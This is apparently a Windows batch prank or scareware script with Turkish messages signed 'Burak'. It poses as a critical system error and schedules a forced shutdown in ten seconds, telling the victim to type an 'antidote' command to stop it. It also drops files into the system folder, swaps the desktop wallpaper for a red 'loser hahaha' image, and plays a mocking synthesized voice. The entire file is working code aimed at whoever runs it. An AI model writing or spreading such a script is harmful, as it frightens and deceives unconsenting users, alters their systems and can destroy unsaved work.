@echo off
title SISTEM KRITIK HATA - CREATORS: BURAK

:: 1. Panzehir Hazırlığı (Bu sefer kesin çalışır)
echo shutdown -a > %temp%\panzehir.bat
copy /y %temp%\panzehir.bat %systemroot%\panzehir.bat >nul 2>&1

:: 2. Arka Plan Hazırlığı
set "wpPath=%temp%\ezik.bmp"
powershell -Command "$bmp = New-Object System.Drawing.Bitmap(1920,1080); $g = [System.Drawing.Graphics]::FromImage($bmp); $g.Clear([System.Drawing.Color]::Black); $font = New-Object System.Drawing.Font('Arial', 100, [System.Drawing.FontStyle]::Bold); $brush =  New-Object System.Drawing.SolidBrush([System.Drawing.Color]::Red); $g.DrawString('EZİK HAHAHA', $font, $brush, 400, 450); $bmp.Save('%wpPath%')"

:: 3. Kapatma Komutu (10 Saniye)
shutdown -s -t 10 -c "HEMEN WINDOWS+R YE BASIP panzehir YAZ YOKSA PC ELDEN GITTI! Creators: Burak"

:: 4. Ekran Mesajı
color 0c
echo ###########################################################
echo #  SISTEMIN KONTROL ALTINA ALINDI - CREATORS: BURAK      #
echo ###########################################################
echo.
echo  VAKIT DOLUYOR... ELINI CABUK TUT!
echo.

:: 5. Son Saniye Efektleri
timeout /t 8 >nul
powershell -Command "Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class WP { [DllImport(\"user32.dll\")] public static extern int SystemParametersInfo(int u, int p, string v, int f); }'; [WP]::SystemParametersInfo(20, 0, '%wpPath%', 3)"

echo Dim speaks, speech > %temp%\ses.vbs
echo speaks="Ezik ha ha ha! Gec kaldin!" >> %temp%\ses.vbs
echo Set speech=CreateObject("sapi.spvoice") >> %temp%\ses.vbs
echo speech.Speak speaks >> %temp%\ses.vbs
start %temp%\ses.vbs

timeout /t 2 >nul
exit